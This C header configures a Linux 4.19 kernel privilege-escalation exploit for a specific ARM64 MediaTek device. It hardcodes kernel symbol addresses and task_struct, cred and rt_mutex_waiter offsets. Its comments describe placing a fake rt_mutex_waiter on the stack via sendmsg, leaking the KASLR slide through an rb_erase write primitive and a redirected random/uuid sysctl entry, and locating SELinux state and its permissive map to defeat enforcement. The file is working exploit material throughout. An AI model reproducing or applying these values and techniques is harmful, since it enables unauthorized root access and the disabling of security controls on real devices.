/* target.h — 4.19 adapter for popsicle sources, wired to extracted target data.
 * All values from: Image kallsyms (text), PREL32 ksymtab + init_task static
 * initializer (data), DWARF of alps-4.19 compiled with target IKCONFIG. */
#ifndef TARGET_H
#define TARGET_H

#define KIMAGE_TEXT_BASE       0xffffff8008080000ULL
/* kallsyms_lookup_name() (kallsyms419_full.json: Tkallsyms_lookup_name)
 * passed as the kln= module param to SukiSU-Nova; its address also gives the
 * module-side KASLR slide (image base = kln - 0xea8c4). */
#define KALLSYMS_LOOKUP_NAME_IMAGE 0xffffff800816a8c4ULL
#define KIMAGE_END             0xffffff80098fa160ULL
#define P0_PAGE_OFFSET         0xffffffc000000000ULL /* 4.19 pre-flip: PAGE_OFFSET = ~0-(1<<(VA_BITS-1))+1 */
#define P0_PHYS_OFFSET         0x40000000ULL
#define P0_KERNEL_PHYS_LOAD    0x40080000ULL
/* 4.19 stack geometry (measured from do_futex / ___sys_sendmsg disassembly):
 *   stale rt_mutex_waiter      = stack_top - 0x338
 *   core_sys_select stack_fds  = stack_top - 0x3a0 (fd_set word 13 == waiter)
 * pselect fd_set reaches only 120 bytes (word 0..14) and zero_fd_set clears
 * the rest, so the 0x50-byte 4.19 waiter cannot be placed by pselect.
 * ___sys_sendmsg's sockaddr_storage 'address' is exactly stack_top - 0x338,
 * so sendmsg(msg_name=80B) is the carrier used by slide and direct routes. */
#define STACK_TOP_TO_RT_WAITER 0x338ULL
#define PSELECT_WAITER_WORD_SHIFT 13  /* legacy pselect path; pselect cannot place the waiter */

/* image-space data symbols */
#define INIT_TASK              0xffffff8009a3d480ULL
#define INIT_CRED              0xffffff8009a48de8ULL
#define PER_CPU_OFFSET         0xffffff8009a2f450ULL
#define LINUX_BANNER_PTR       0xffffff8009a3c7a0ULL
#define SYSTEM_STATE           0xffffff8009a2eb00ULL
#define INIT_NET               0xffffff8009b8a640ULL
#define INIT_PID_NS            0xffffff8009a48aa0ULL
#define INIT_UTS_NS            0xffffff8009a3c5e8ULL

/* slide anchors (4.19 adaptation) */
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE 0xffffff8009cb45d4ULL /* sysctl_bootid */
#define SLIDE_RANDOM_BOOT_ID_DATA 0xffffff8009cb45d4ULL /* sysctl_bootid */
#define SLIDE_INIT_TASK_IMAGE     0xffffff8009a3d480ULL
#define SLIDE_LOGGERS_0_1         0xffffff8009a32790ULL
#define SLIDE_NFULNL_LOGGER       0xffffff8009a32860ULL
#define SLIDE_NFULNL_LOGGER_IMAGE 0xffffff8009a32860ULL /* nfulnl_logger struct */
#define SLIDE_LOGGERS_0_1_IMAGE   0xffffff8009a32790ULL /* &loggers[0][NF_LOG_TYPE_ULOG] = loggers+8 (nf_log_register: 0x19b2788 + 8; nfulnl_logger=0x...a32860, diff 0xD0) */
#define SLIDE_ROOT_TASK_GROUP_IMAGE 0xffffff8009bf1a40ULL
/* 4.19 inode-ino leak: /proc/self/maps prints "%lu" inode (numeric, no NUL
 * truncation issue).  Point the fake vma->vm_file->f_inode at
 *   (mm + MM_GET_UNMAPPED_AREA_OFF - INODE_I_INO_OFF)
 * so inode->i_ino reads mm->get_unmapped_area (a kernel text pointer) and
 * inode->i_sb reads mm->mm_rb (a valid pointer whose +s_dev is readable). */
#define INODE_I_SB_OFF             0x28
#define INODE_I_INO_OFF            0x40
#define MM_GET_UNMAPPED_AREA_OFF   0x20
#define SLIDE_ARCH_GET_UNMAPPED_AREA_IMAGE          0xffffff800823b928ULL
#define SLIDE_ARCH_GET_UNMAPPED_AREA_TOPDOWN_IMAGE  0xffffff800823bb10ULL /* init_task.sched_task_group static init */
/* random_table (drivers/char/random.c, 4.19) — found statically in Image:
 *   entry0 @ 0xffffff8009ab3248 (procname "poolsize" = 0xffffff8009707df4,
 *                                data = &sysctl_poolsize = 0xffffff8009ab3238)
 *   boot_id @ 0xffffff8009ab3348 (procname ptr @ +0, .data @ +8 = 0x9cb45d4,
 *                                 maxlen=16, mode=0444, proc_handler=proc_do_uuid)
 *   uuid    @ 0xffffff8009ab3388 (same handler, .data == NULL)
 * Slide leak: write random_table[0] address into uuid's .data field using the
 * rb_erase write primitive (tree_left=target, tree_pc=value), then read
 * /proc/sys/kernel/random/uuid: bytes 0..7 = random_table[0].procname (image
 * VA + slide), bytes 8..15 = random_table[0].data (overwritten by the
 * __rb_change_child side write). boot_id stays intact for the direct oracle.
 */
#define RANDOM_TABLE_IMAGE                  0xffffff8009ab3248ULL
#define RANDOM_TABLE_BOOTID_DATA_FIELD_IMAGE 0xffffff8009ab3350ULL /* boot_id ctl_table .data slot (entry 0x9ab3348: +0 procname, +8 data = 0x9cb45d4) */
/* uuid entry (0xffffff8009ab3388) has .data == NULL; redirecting it to
 * random_table leaves boot_id (.data == &sysctl_bootid) untouched, which the
 * direct stage uses as its write-oracle. */
#define RANDOM_TABLE_UUID_DATA_FIELD_IMAGE  0xffffff8009ab3390ULL
#define RANDOM_TABLE_POOLSIZE_PROCNAME_IMAGE 0xffffff8009707df4ULL

#define ROOT_TASK_GROUP_VA        0xffffff8009bf1a40ULL
/* 4.19 mm_struct (DWARF, probe2) */
#define MM_MMAP_OFF               0x000ULL
#define MM_BINFMT_OFF             0x2f0ULL  /* struct linux_binfmt *binfmt */
/* elf_format (fs/binfmt_elf.c), found in Image: linux_binfmt list at
 * 0xffffff8009a73400 -> load_elf_binary ptr @+0x18, elf_core_dump @+0x28,
 * min_coredump=0x1000 @+0x30. */
/* Two linux_binfmt structs exist in Image (both load_binary=load_elf_binary?):
 *   0xffffff8009a733c8  (load @+0x18 -> 0x82dae1c, core 0x82dc310)
 *   0xffffff8009a73400  (load @+0x18 -> 0x82dd854, core 0x82dedc4)
 * On-device leak: mm->binfmt (mm+0x2f0) = 0xffffff9...733c8+s -> the 64-bit
 * elf_format is 0x9a733c8.  (slide = leaked - 0x9a733c8 = 0x185ee00000, 2MB
 * aligned; the previously assumed 0x9a73400 gave a non-aligned slide.) */
#define ELF_FORMAT_OFF            0x19f33c8ULL
#define ELF_FORMAT_IMAGE          (KIMAGE_TEXT_BASE + ELF_FORMAT_OFF)


#define ENTRY_TASK             0xffffff8009a3d480ULL /* unused: port walks task list */
#define ROOT_TASK_GROUP        0xffffff8009bf1a40ULL /* static init value */
#define SELINUX_ENFORCING      0ULL                  /* runtime-resolve TODO; gated off */

/* rt_mutex_waiter (MTK 4.19: tree_entry,pi_tree_entry,task,lock,prio,deadline) */
#define WAITER_TREE_ENTRY_OFF      0
#define WAITER_PI_TREE_ENTRY_OFF   24
#define WAITER_TASK_OFF            48
#define WAITER_LOCK_OFF            56
#define WAITER_WAKE_STATE_OFF      64   /* no wake_state in 4.19: prio slot, keep 0 */
#define WAITER_PRIO_OFF            64
#define WAITER_DEADLINE_OFF        72
#define WAITER_WW_CTX_OFF          0x48  /* no ww_ctx in 4.19: park on deadline */

#define FAKE_WAITER_TREE_PRIO_OFF        64
#define FAKE_WAITER_TREE_DEADLINE_OFF    72
#define FAKE_WAITER_PI_TREE_ENTRY_OFF    24
#define FAKE_WAITER_PI_TREE_PRIO_OFF     64
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 72
#define FAKE_WAITER_TASK_OFF             48
#define FAKE_WAITER_LOCK_OFF             56
#define FAKE_WAITER_WAKE_STATE_OFF       64
#define FAKE_WAITER_WW_CTX_OFF           0x48

/* task_struct (DWARF) */
#define FAKE_TASK_USAGE_OFF        48
#define FAKE_TASK_PRIO_OFF         120
#define FAKE_TASK_NORMAL_PRIO_OFF  128
#define FAKE_TASK_TASK_GROUP_OFF   824
#define FAKE_TASK_PI_LOCK_OFF      2092
#define FAKE_TASK_PI_WAITERS_OFF   2104
#define FAKE_TASK_PI_TOP_TASK_OFF  2120
#define FAKE_TASK_PI_BLOCKED_ON_OFF 2128
#define FAKE_TASK_UCLAMP_REQ_OFF   1064
#define FAKE_TASK_UCLAMP_OFF       1072
#define TASK_REAL_CRED_OFF         1880
#define TASK_CRED_OFF              1888
#define TASK_PID_OFF               1456
#define TASK_TGID_OFF              1460
#define TASK_COMM_OFF              1896
#define TASK_TASKS_OFF             1200
#define TASK_GROUP_LEADER_OFF      1520   /* 0x5f0 */
#define TASK_PTRACED_OFF           1528   /* 0x5f8 list_head ptraced */
#define TASK_REAL_PARENT_OFF        1472   /* 0x5c0 */
#define TASK_CHILDREN_OFF          1488   /* 0x5d0 list_head children */
#define TASK_SIBLING_OFF           1504   /* 0x5e0 list_head sibling */
/* selinux_state static address: adrp/add refs in cred_has_capability
 * (objdump 0x39defc: adrp x0,0x1c08000; add x0,x0,#0xfa8) and selinux_file_open
 * (0x39a114) -> image 0xffffff8009c88fa8.  CONFIG_SECURITY_SELINUX_DEVELOP is
 * not set, so the struct is { bool disabled; bool checkreqprot;
 * bool initialized; bool policycap[6]; bool android_netlink_route;
 * bool android_netlink_getneigh; pad; void *avc; void *ss; } and
 * initialized sits at +2 (security_compute_av `ldrb w8,[x19,#2]`). */
#define SELINUX_STATE_IMAGE        0xffffff8009c88fa8ULL
#define SELINUX_STATE_INITIALIZED_OFF 2
/* selinux_ss (security/selinux/ss/services.c:83 `static struct selinux_ss
 * selinux_ss;`): selinux_ss_init() disasm (objdump 0x3aaec4: adrp x20,
 * 0x1c0d000; add x20,x20,#0xc58) -> image 0xffffff8009c8dc58.
 * struct selinux_ss { sidtab*@0; policydb@8; rwlock@0x1f8; u32 latest@0x200; ...}.
 * security_compute_av does `add x0,x28,#0x1d0; bl ebitmap_get_bit` where
 * x28 = selinux_state.ss -> policydb.permissive_map is at selinux_ss+0x1d0
 * (struct ebitmap { node*@0; u32 highbit@8; }).  In the loaded policy the
 * type "kernel" (SECINITSID_KERNEL) has type value 0x1ff = 511
 * (policy symtab entry: len=6, value=0x1ff). */
#define SELINUX_SS_IMAGE            0xffffff8009c8dc58ULL
#define SELINUX_SS_PERMISSIVE_MAP_OFF 0x1d0
#define SELINUX_KERNEL_TYPE_VALUE   511

#endif
